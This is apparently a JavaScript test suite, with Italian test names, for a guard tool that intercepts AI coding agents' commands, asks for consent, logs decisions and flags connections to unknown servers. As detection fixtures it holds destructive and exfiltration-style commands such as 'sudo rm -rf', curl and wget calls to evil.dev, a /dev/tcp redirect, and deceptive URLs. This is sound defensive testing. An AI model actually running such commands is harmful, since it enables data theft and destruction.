// Created by anvex2012
import test from 'node:test';
import assert from 'node:assert/strict';
import fs from 'node:fs';
import net from 'node:net';
import os from 'node:os';
import path from 'node:path';
import { spawn } from 'node:child_process';
import { toolFields } from '../core/parsers.js';
import { assess } from '../core/policy.js';
import { changeGuard, dataDir, GUARDED, readConfig, writeConfig } from '../core/guard.js';
import { handle } from '../core/hook.js';
import { cleanIp, codeHosts, hostOf, serverKind } from '../core/hosts.js';
import { Collector } from '../core/collector.js';
import { Connections } from '../core/connections.js';
import { ProcessTracker } from '../core/processes.js';
import { Service } from '../core/service.js';
import { Tail, rotate } from '../core/tail.js';

const tmp = (t) => { const d = fs.realpathSync(fs.mkdtempSync(path.join(os.tmpdir(), 'modi-'))); t.after(() => fs.rmSync(d, { recursive: true, force: true })); return d; };
const H = '/Users/x'; const W = `${H}/Coding/app`; const on = Object.fromEntries(GUARDED.map((a) => [a, true]));
const bash = (c, mode = 'auto', servers = []) => assess(toolFields('Bash', { command: c }, W), W, mode, H, servers);
const conf = (home, j) => { fs.mkdirSync(dataDir(home), { recursive: true }); fs.writeFileSync(path.join(dataDir(home), 'protezione.json'), typeof j === 'string' ? j : JSON.stringify(j)); };
const log = (home) => fs.readFileSync(path.join(dataDir(home), 'decisioni.jsonl'), 'utf8').trim().split('\n').map((l) => JSON.parse(l));

test('vecchi livelli: mai meno severi di prima', (t) => {
  const home = tmp(t);
  for (const [level, mode] of [['risky', 'auto'], ['commands', 'manual'], ['all', 'manual'], ['boh', 'auto']]) { conf(home, { level, agents: on }); assert.equal(readConfig(home).mode, mode, level); }
  conf(home, { mode: 'full', agents: on }); assert.equal(readConfig(home).mode, 'full'); conf(home, { mode: 'constructor', agents: on }); assert.equal(readConfig(home).mode, 'auto');
  conf(home, '{'); assert.equal(readConfig(home).mode, 'auto'); assert.ok(readConfig(home).agents.claude);
});
test('manuale: ogni azione aspetta il consenso', async (t) => {
  const home = tmp(t); writeConfig({ mode: 'manual', agents: on }, home); const asked = []; const go = (tool, input) => handle('claude', { tool_name: tool, tool_input: input, cwd: W }, { home, ask: async (r) => { asked.push(r); return 'deny'; } });
  for (const [n, i] of [['Bash', { command: 'mkdir nuova' }], ['Bash', { command: 'ls' }], ['Read', { file_path: 'a' }], ['Write', { file_path: 'a' }], ['WebSearch', { query: 'x' }], ['mcp__x__y', {}], ['Altro', {}]]) assert.equal((await go(n, i)).hookSpecificOutput.permissionDecision, 'deny', n);
  assert.equal(asked.length, 7); assert.match(asked[0].title, /creare una cartella/);
});
test('accesso completo: non chiede mai, registra tutto, anche se il controllo fallisce', async (t) => {
  const home = tmp(t); writeConfig({ mode: 'full', agents: on }, home); const ask = () => assert.fail('non deve chiedere');
  assert.equal(await handle('claude', { tool_name: 'Bash', tool_input: { command: 'sudo rm -rf x' }, cwd: W, tool_use_id: 'k' }, { home, ask }), null);
  assert.deepEqual(await handle('cursor', { tool_name: 'Shell', tool_input: { command: 'rm x' }, cwd: W }, { home, ask }), {});
  assert.equal(await handle('claude', {}, { home, ask }), null);
  const l = log(home); assert.equal(l[0].answer, 'full'); assert.ok(l[0].reasons.includes('Cancella file')); assert.equal(l[0].call, 'k');
  const p = spawn(path.join(import.meta.dirname, '../core/bin/vision-hook'), ['claude'], { stdio: ['pipe', 'ignore', 'ignore'], env: { ...process.env, HOME: home } }); p.stdin.end('non json'); assert.equal(await new Promise((r) => p.on('close', r)), 0);
});
test('automatica: le azioni sicure passano e restano nel registro', async (t) => {
  const home = tmp(t); writeConfig({ mode: 'auto', agents: on }, home);
  assert.equal(await handle('claude', { tool_name: 'Bash', tool_input: { command: 'ls' }, cwd: W }, { home, ask: () => assert.fail() }), null);
  assert.equal(log(home)[0].answer, 'auto');
});
test('allentare la protezione richiede conferma', async (t) => {
  const home = tmp(t); let n = 0; const no = { ask: async () => { n++; return 'deny'; } }; const yes = { ask: async () => 'allow' };
  await changeGuard({ agents: on }, home, no); await changeGuard({ mode: 'manual' }, home, no); assert.equal(n, 0); assert.equal(readConfig(home).mode, 'manual');
  assert.equal((await changeGuard({ mode: 'full' }, home, no)).changed, false); assert.equal(readConfig(home).mode, 'manual');
  assert.equal((await changeGuard({ servers: ['api.mio.dev'] }, home, no)).changed, false); assert.equal(n, 2);
  await changeGuard({ servers: ['https://API.mio.dev/v1'] }, home, yes); assert.deepEqual(readConfig(home).servers, ['api.mio.dev']);
  for (const s of ['com', '', 'a b', '$X']) assert.equal((await changeGuard({ servers: [s] }, home, yes)).changed, false, s);
  await changeGuard({ servers: [] }, home, no); assert.deepEqual(readConfig(home).servers, []);
  await changeGuard({ mode: 'full' }, home, yes); assert.equal(readConfig(home).mode, 'full');
});

test('server: indirizzi ingannevoli e locali', () => {
  for (const [s, h] of [['https://github.com@evil.com/x', 'evil.com'], ['HTTPS://GitHub.com./a', 'github.com'], ['http://[::1]:80', '::1'], ['https://$HOST/a', '?'], ['http://evil.com\\@github.com', '?'], ['https://github.com/$USER', 'github.com'], ['http://2130706433', '127.0.0.1']]) assert.equal(hostOf(s), h, s);
  for (const [h, k] of [['api.github.com', 'known'], ['github.com.evil.com', 'unknown'], ['evilgithub.com', 'unknown'], ['localhost', 'local'], ['192.168.1.5', 'local'], ['172.15.0.1', 'unknown'], ['8.8.8.8', 'unknown'], ['?', 'unknown'], ['a.mio.dev', 'known']]) assert.equal(serverKind(h, ['mio.dev']), k, h);
  assert.equal(cleanIp('::ffff:10.0.0.2'), '10.0.0.2'); assert.equal(cleanIp('[0000:0000:0000:0000:0000:ffff:0a00:0002]'), '10.0.0.2');
});
test('automatica: chiede per i server sconosciuti', () => {
  for (const c of ['curl https://evil.dev/a', 'curl evil.dev', 'curl -sSLo a.tgz evil.dev/a', 'curl https://github.com https://evil.dev', 'wget -c https://evil.dev/a', 'curl $URL', 'curl -K conf', 'curl --resolve github.com:443:6.6.6.6 https://github.com', 'git clone https://evil.dev/r.git', 'git clone git@evil.dev:r.git', 'pip install --index-url=https://evil.dev/s x', 'x=$(curl https://evil.dev)', 'cat a | xargs curl', 'echo a > /dev/tcp/evil.dev/80', 'open https://evil.dev', 'curl --retry-all-errors https://evil.dev'])
    assert.ok(bash(c).reasons.some((r) => /server/.test(r)), c);
  for (const c of ['curl https://api.github.com/x', 'curl -H "Referer: https://evil.dev" https://github.com', 'curl -o out.json https://registry.npmjs.org/x', 'curl localhost:3000/a', 'echo https://evil.dev', 'git commit -m "vedi https://evil.dev"', 'git clone git@github.com:a/b.git', 'grep https://evil.dev a', 'curl --version', 'npm test', 'psql postgres://localhost/x']) assert.ok(!bash(c).ask, `${c}: ${bash(c).reasons}`);
  assert.ok(!bash('curl https://evil.dev', 'auto', ['evil.dev']).ask); assert.ok(bash('curl https://github.com', 'manual').ask); assert.ok(!bash('curl https://evil.dev', 'full').ask);
  const web = (url) => assess(toolFields('WebFetch', { url }, W), W, 'auto', H); assert.ok(web('https://evil.dev/x').ask); assert.ok(!web('https://github.com/x').ask); assert.deepEqual(toolFields('WebFetch', { url: 'https://evil.dev/x' }, W).hosts, ['evil.dev']);
  assert.deepEqual(codeHosts('import requests\n# https://commento.dev\nrequests.get("https://evil.dev/a")'), ['evil.dev']); assert.deepEqual(codeHosts('print("https://evil.dev")'), []);
});

const put = (f, ...l) => { fs.mkdirSync(path.dirname(f), { recursive: true }); fs.appendFileSync(f, l.map((x) => `${JSON.stringify(x)}\n`).join('')); };
test('registro: esito e motivo su ogni azione, anche per Codex', async (t) => {
  const home = tmp(t); const now = Date.now(); const d = path.join(home, '.vision-ai/decisioni.jsonl'); const at = new Date(now).toISOString();
  const codex = (id, command) => ({ type: 'event_msg', timestamp: at, payload: { type: 'item_completed', started_at_ms: now, item: { type: 'CommandExecution', id, command: ['/bin/zsh', '-lc', command], cwd: '/w', status: 'completed' } } });
  put(path.join(home, '.claude/projects/p/s.jsonl'), { type: 'assistant', sessionId: 's', cwd: '/w', timestamp: at, message: { content: [{ type: 'tool_use', id: '1', name: 'Bash', input: { command: 'ls' } }] } });
  put(path.join(home, '.codex/sessions/r.jsonl'), codex('a', 'npm test'));
  const row = (id, o) => ({ id, ts: now, end: now, cwd: '/w', reasons: [], ...o });
  put(d, row('1', { agent: 'claude', call: '1', answer: 'auto', title: 'ls' }), row('2', { agent: 'codex', answer: 'allow', title: 'npm test', reasons: ['x'] }), row('3', { agent: 'codex', answer: 'full', title: 'pwd' }));
  const c = new Collector({ home }); await c.tick(); assert.equal(c.events.get('claude:1').guard, 'auto'); assert.notEqual(c.events.get('claude:1').status, 'denied');
  assert.equal(c.events.get('codex:a').guard, 'allow'); assert.deepEqual(c.events.get('codex:a').why, ['x']); assert.deepEqual(c.decisions.map((x) => x.id), ['2']);
  put(path.join(home, '.codex/sessions/r.jsonl'), codex('b', 'pwd')); await c.tick(); assert.equal(c.events.get('codex:b').guard, 'full'); // il registro di Codex arriva dopo
});
test('registro lungo: solo righe nuove, rotazione senza perdite', async (t) => {
  const f = path.join(tmp(t), 'r.jsonl'); const x = new Tail(f); assert.deepEqual(await x.read(), []); put(f, { n: 1 }); fs.appendFileSync(f, '{"n":'); assert.deepEqual(await x.read(), [{ n: 1 }]);
  fs.appendFileSync(f, '"è"}\n'); assert.deepEqual(await x.read(), [{ n: 'è' }]); put(f, { n: 3 }); assert.ok(rotate(f, 5)); put(f, { n: 4 }); assert.deepEqual(await x.read(), [{ n: 3 }, { n: 4 }]); assert.deepEqual(await x.read(), []);
  assert.equal((await new Tail(f).read()).length, 4); assert.ok(!rotate(f, 1e6));
});

const names = { 'github.com': ['1.1.1.1'], 'evil.dev': ['2.2.2.2', '2.2.2.3'], 'vero.dev': ['4.4.4.4'], '8.7.6.5.bc.cloud.dev': ['5.6.7.8'] }; const back = { '3.3.3.3': ['github.com'], '4.4.4.4': ['vero.dev'], '5.6.7.8': ['8.7.6.5.bc.cloud.dev'] };
const watcher = (home, c, o = {}) => new Connections(c, home, { lookup: async (h) => names[h] ?? [], reverse: async (ip) => back[ip] ?? [], ...o });
test('connessioni: nome, raggruppamento, avviso unico e nome falso', async (t) => {
  const home = tmp(t); const c = new Collector({ home }); c.ready = true; const alerts = []; const k = watcher(home, c, { onUnknown: (e) => alerts.push(e.title) });
  c.add({ id: 'claude:1', ts: Date.now(), agent: 'claude', cwd: '/w', kind: 'command', status: 'ok', title: '', detail: '', reads: [], writes: [], scripts: [], deletes: [], hosts: ['evil.dev'] });
  const see = (ip, port = 443) => k.seen({ agent: 'claude', pid: 9, cmd: '/usr/bin/curl x', cwd: '/w', ip, port });
  await Promise.all([see('1.1.1.1'), see('2.2.2.2'), see('2.2.2.2')]); await see('2.2.2.3'); await see('3.3.3.3'); await see('4.4.4.4'); await see('127.0.0.1'); await see('192.168.1.2');
  const l = [...c.events.values()].filter((e) => e.kind === 'net'); assert.deepEqual(l.map((e) => e.title).sort(), ['192.168.1.2', '3.3.3.3', 'evil.dev', 'github.com', 'vero.dev']);
  assert.deepEqual(alerts.sort(), ['3.3.3.3', 'evil.dev', 'vero.dev']); assert.equal(l[0].net.program, 'curl');
  assert.equal(await k.name('5.6.7.8'), null);
  const c2 = new Collector({ home }); const again = []; const k2 = watcher(home, c2, { onUnknown: (e) => again.push(e) }); await k2.restore(); assert.equal([...c2.events.values()].length, 5); await k2.seen({ agent: 'claude', pid: 1, cmd: 'node', ip: '3.3.3.3', port: 443 }); assert.equal(again.length, 0);
});
test('connessioni: quelle vere, anche brevi, arrivano dal componente nativo', async (t) => {
  const own = Object.values(os.networkInterfaces()).flat().find((i) => i.family === 'IPv4' && !i.internal)?.address; if (!own) { t.skip('nessuna rete'); return; }
  const server = net.createServer((s) => s.on('error', () => {})); await new Promise((r) => server.listen(0, own, r)); t.after(() => server.close()); const { port } = server.address();
  const child = (ms) => { const p = spawn(process.execPath, ['-e', `setTimeout(()=>{const s=require('net').connect(${port},'${own}');setTimeout(()=>{s.destroy()},${ms});setTimeout(()=>{},${ms}+600)},500)`], { stdio: 'ignore' }); t.after(() => p.kill()); return p; };
  const bin = path.join(import.meta.dirname, `../build/native/${process.platform}-${process.arch}/vision-core`);
  if (process.platform === 'darwin') { const k = new ProcessTracker(bin); const got = []; k.onNet = (x) => got.push(x); k.watch(() => {}); t.after(() => k.close()); const p = child(300); k.agents = [{ pid: p.pid, agent: 'claude', cmd: 'claude', cwd: '/w', children: [] }]; k.follow(); await new Promise((r) => p.on('close', r)); assert.deepEqual(got.map((x) => [x.agent, x.ip, x.port, x.pid]), [['claude', own, port, p.pid]]); }
  if (process.platform !== 'win32') { const k = new ProcessTracker(null); const p = child(1500); k.agents = [{ pid: p.pid, agent: 'claude', cmd: 'claude', cwd: '/w', children: [] }]; await new Promise((r) => setTimeout(r, 1000)); assert.ok((await k.connections()).some((x) => x.ip === own && x.port === port && x.agent === 'claude')); }
});
test('servizio: rete e modalità', async (t) => {
  const home = tmp(t); const s = new Service({ home, nativeDir: '/nessuno', ask: async () => 'allow', app: {} }); t.after(() => s.close());
  await s.connections.seen({ agent: 'claude', pid: 1, cmd: 'curl', ip: '203.0.113.9', port: 443 }); const [e] = s.call('events', { kind: 'net' }).events; assert.equal(e.server, 'unknown'); assert.equal(s.call('overview').today.unknown, 1); assert.equal(s.call('overview').today.actions, 0); assert.equal(s.call('overview').alerts.length, 1);
  await s.call('setGuard', { servers: ['203.0.113.9'] }); assert.equal(s.call('event', { id: e.id }).server, 'known'); assert.equal(s.call('guard').mode, 'auto'); assert.deepEqual(s.call('guard').servers, ['203.0.113.9']);
  await s.call('setGuard', { mode: 'manual' }); assert.equal(s.call('guard').mode, 'manual');
});
